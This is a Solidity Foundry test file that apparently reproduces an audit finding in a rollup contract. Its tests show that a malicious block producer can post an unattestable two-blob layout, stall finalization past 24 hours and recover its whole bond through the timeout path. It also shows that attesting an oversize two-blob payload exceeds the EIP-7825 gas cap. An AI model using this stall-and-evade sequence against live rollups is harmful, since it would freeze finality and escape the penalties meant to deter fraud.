// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {IntmaxRollup} from "../src/IntmaxRollup.sol";
import {BlobKZGVerifierExt} from "../src/BlobKZGVerifier.sol";
import {MockPinnedMleVerifierV2} from "./helpers/MockPinnedMleVerifierV2.sol";

/// @dev Off-chain helper used only by `test_oversizeCanonicalTwoBlobAttestationExceedsEip7825`
///      to compute Fiat-Shamir (h, z, y) tuples for mocking the 0x0a precompile on synthetic
///      two-blob payloads. `IntmaxRollup` itself is always wired to an unmodified
///      `BlobKZGVerifierExt` instance.
contract FraudEvasionUnattestableBlobEvalHelper is BlobKZGVerifierExt {
    function evaluation(bytes calldata proofBytes, uint256 blobIndex, bytes calldata c)
        external
        view
        returns (bytes32 versionedHash, uint256 z, uint256 y)
    {
        return _blobEvaluation(proofBytes, blobIndex, c);
    }
}

/// @title FraudEvasionUnattestableBlobLayoutTest
/// @notice Demonstrates that a malicious allow-listed producer can commit to a blob layout
///         that no `proofBytes` can attest before `FINALIZE_DEADLINE_BLOCKS`, stalling
///         finalization indefinitely while evading bond forfeiture via the proof-free timeout path.
///
///         - `test_realKzg_control_canonicalPostIsConvicted`: control using the real 0x0a
///           point-evaluation precompile and the canonical EIP-4844 golden vector from
///           `test/BlobKzgPairing.t.sol:259-265` (`SimpleCoder("abc\n")`).
///         - `test_realKzg_extraBlob_twoCycles_over24h_zeroForfeit`: two consecutive stall cycles
///           (> 7,200 L1 blocks, > 24 hours) using the real 0x0a precompile, zero forfeiture,
///           and full bond recovery.
///         - `test_oversizeCanonicalTwoBlobAttestationExceedsEip7825`: canonical two-blob payload
///           of `TWO_BLOB_CAPACITY` (253,921 bytes, equal to `MAX_COMPACT_PROOF_BYTES_V2`) whose
///           single-tx attestation exceeds the EIP-7825 per-transaction cap (16,777,216 gas) even
///           when the 0x0a precompile is mocked as free.
contract FraudEvasionUnattestableBlobLayoutTest is Test {
    uint256 internal constant BLS_MODULUS =
        0x73eda753299d7d483339d80809a1d80553bda402fffe5bfeffffffff00000001;
    uint256 internal constant BASE = 0.1 ether;
    uint256 internal constant POST = 0.001 ether;
    uint256 internal constant EIP7825_CAP = 16_777_216;

    // Golden vector from test/BlobKzgPairing.t.sol:259-265 (real Ethereum KZG ceremony).
    bytes internal constant PAYLOAD = hex"6162630a";
    bytes internal constant C =
        hex"99286fb3dd61b63bade1c18561ea7c312f52efa4a8dd8b5b2bf4cd238bae270d0503e3d3aca779414c00312c8fd85596";
    bytes internal constant P =
        hex"993e421e329cae93d0bc282910dc6999fe1a66a763c21ac31df45faf792746c042fd8e7f3095531188c77dc457f987ae";
    bytes32 internal constant H0 = 0x01a8ca638239641d743640160da7cfa710d92709bbdd27c340b92d57b6f9e19a;

    IntmaxRollup internal rollup;
    BlobKZGVerifierExt internal kzgVerifier;
    FraudEvasionUnattestableBlobEvalHelper internal evalHelper;
    bytes32 internal genesis = keccak256("genesis");
    address internal producer = makeAddr("maliciousProducer");
    address internal reporter = makeAddr("reporter");
    address internal treasury = makeAddr("treasury");
    bytes32 internal root = keccak256("root");

    function setUp() public {
        MockPinnedMleVerifierV2 validity = new MockPinnedMleVerifierV2(31337);
        validity.setFraudVerdict(0); // every attested proof is classified INVALID (convicting)
        rollup = new IntmaxRollup(treasury, validity, new MockPinnedMleVerifierV2(31337), genesis, BASE, POST);
        kzgVerifier = new BlobKZGVerifierExt();
        evalHelper = new FraudEvasionUnattestableBlobEvalHelper();
        rollup.setKzgVerifier(kzgVerifier);
        rollup.setBlockProducer(producer, true);
        vm.deal(producer, 10 ether);
    }

    function _batch() internal view returns (IntmaxRollup.SubBlock[] memory batch) {
        batch = new IntmaxRollup.SubBlock[](1);
        batch[0] = IntmaxRollup.SubBlock({
            channelId: 7, timestamp: uint64(block.timestamp), txTreeRoot: keccak256("junk"), keyIds: new uint32[](0)
        });
    }

    function _pis(bytes32 r) internal view returns (IntmaxRollup.ValidityPublicInputs memory) {
        return IntmaxRollup.ValidityPublicInputs({
            initialBlockNumber: 0,
            initialBlockChain: rollup.blockHashChainAt(0),
            initialExtCommitment: genesis,
            finalBlockNumber: rollup.blockNumber(),
            finalBlockChain: rollup.blockHashChain(),
            finalExtCommitment: r,
            prover: address(0)
        });
    }

    function _post(bytes32[] memory hashes, uint256 value) internal {
        vm.blobhashes(hashes);
        bytes32 pin = rollup.pendingChainsPin();
        IntmaxRollup.SubBlock[] memory batch = _batch();
        vm.prank(producer);
        rollup.postBlockAndSubmit{value: value}(batch, keccak256(PAYLOAD), uint32(PAYLOAD.length), root, pin);
    }

    /// Control with the REAL 0x0a precompile: the canonical single-blob post is attested and convicted.
    function test_realKzg_control_canonicalPostIsConvicted() public {
        bytes32[] memory hashes = new bytes32[](1);
        hashes[0] = H0;
        _post(hashes, BASE + POST);
        rollup.attestProofData(0, PAYLOAD, bytes.concat(C, P)); // real 0x0a accepts
        vm.prank(reporter);
        assertTrue(rollup.fraudProof(0, root, _pis(root), PAYLOAD));
        (uint96 bal,,) = rollup.bonds(producer);
        assertEq(bal, 0, "bond forfeited");
    }

    /// Attack with the REAL 0x0a precompile, repeated twice (> 24h of stall), zero forfeiture.
    function test_realKzg_extraBlob_twoCycles_over24h_zeroForfeit() public {
        bytes32[] memory hashes = new bytes32[](2);
        hashes[0] = H0;
        hashes[1] = bytes32(uint256(0x01) << 248 | uint256(keccak256("any second blob")) >> 8);
        uint256 start = vm.getBlockNumber();
        for (uint256 cycle = 0; cycle < 2; cycle++) {
            _post(hashes, cycle == 0 ? BASE + POST : 0); // bond reused, no top-up on cycle 2
            uint256 id = rollup.nextSubmissionId() - 1;
            IntmaxRollup.ValidityPublicInputs memory pis = _pis(root);
            vm.expectRevert(BlobKZGVerifierExt.SubmissionCommitmentMismatch.selector);
            rollup.attestProofData(id, PAYLOAD, bytes.concat(C, P));
            vm.prank(reporter);
            assertFalse(rollup.fraudProof(id, root, pis, PAYLOAD));
            assertFalse(rollup.finalize(id, root, pis, PAYLOAD));
            vm.roll(vm.getBlockNumber() + 3601);
            vm.prank(reporter);
            assertTrue(rollup.fraudProof(id, root, pis, "")); // timeout removal
            (uint96 bal, uint48 posted, uint48 released) = rollup.bonds(producer);
            assertEq(bal, BASE + POST, "bond intact");
            assertEq(posted, released);
        }
        assertGt(vm.getBlockNumber() - start, 7200, "stall exceeded 7,200 L1 blocks (~24h)");
        assertEq(rollup.pendingWithdrawals(reporter), 0);
        assertEq(rollup.pendingWithdrawals(treasury), 0);
        uint256 before = producer.balance;
        vm.prank(producer);
        rollup.withdrawBond(BASE + POST);
        assertEq(producer.balance - before, BASE + POST);
    }

    /// Oversize-but-CANONICAL two-blob payload (TWO_BLOB_CAPACITY bytes). Even with a free (mocked)
    /// KZG oracle, attestation cannot complete inside the EIP-7825 per-transaction gas cap.
    function test_oversizeCanonicalTwoBlobAttestationExceedsEip7825() public {
        uint256 len = (2 * 4096 - 1) * 31;
        bytes memory big = new bytes(len);
        for (uint256 i = 0; i < len; i++) {
            big[i] = bytes1(uint8(uint256(keccak256(abi.encode(i / 32))) >> (i % 32)) | 1);
        }
        bytes memory c0 = new bytes(48);
        bytes memory c1 = new bytes(48);
        bytes memory p = new bytes(48);
        for (uint256 i = 0; i < 48; i++) {
            c0[i] = 0x11;
            c1[i] = 0x33;
            p[i] = 0x22;
        }
        (bytes32 h0, uint256 z0, uint256 y0) = evalHelper.evaluation(big, 0, c0);
        (bytes32 h1, uint256 z1, uint256 y1) = evalHelper.evaluation(big, 1, c1);
        vm.mockCall(
            address(0x0a),
            bytes.concat(h0, bytes32(z0), bytes32(y0), c0, p),
            abi.encode(uint256(4096), BLS_MODULUS)
        );
        vm.mockCall(
            address(0x0a),
            bytes.concat(h1, bytes32(z1), bytes32(y1), c1, p),
            abi.encode(uint256(4096), BLS_MODULUS)
        );
        bytes32[] memory hashes = new bytes32[](2);
        hashes[0] = h0;
        hashes[1] = h1;
        _post(hashes, BASE + POST);

        bytes memory sidecars = bytes.concat(c0, p, c1, p);
        bytes memory callData = abi.encodeCall(IntmaxRollup.attestProofData, (0, big, sidecars));
        uint256 zeros;
        for (uint256 i = 0; i < callData.length; i++) {
            if (callData[i] == 0) zeros++;
        }
        uint256 nonzeros = callData.length - zeros;
        uint256 intrinsic = 21_000 + zeros * 4 + nonzeros * 16;

        // The whole transaction must fit EIP-7825's cap; the execution budget is cap - intrinsic.
        uint256 execBudget = EIP7825_CAP - intrinsic;
        (bool okCapped,) = address(rollup).call{gas: execBudget}(callData);
        emit log_named_uint("calldata bytes", callData.length);
        emit log_named_uint("intrinsic (EIP-2028)", intrinsic);
        emit log_named_uint("execution budget under EIP-7825", execBudget);
        assertFalse(okCapped, "attestation cannot complete within the EIP-7825 cap");
        vm.prank(reporter);
        assertFalse(rollup.fraudProof(0, root, _pis(root), big), "unattested => cannot convict");

        // Uncapped (forge has no 7825 cap): the same canonical bytes DO attest, so the only obstacle is gas.
        uint256 g = gasleft();
        (bool okFree,) = address(rollup).call(callData);
        uint256 exec = g - gasleft();
        assertTrue(okFree, "payload is canonical: attestation fails only for gas");
        emit log_named_uint("execution gas (uncapped)", exec);
        emit log_named_uint("total tx gas", intrinsic + exec);
    }
}
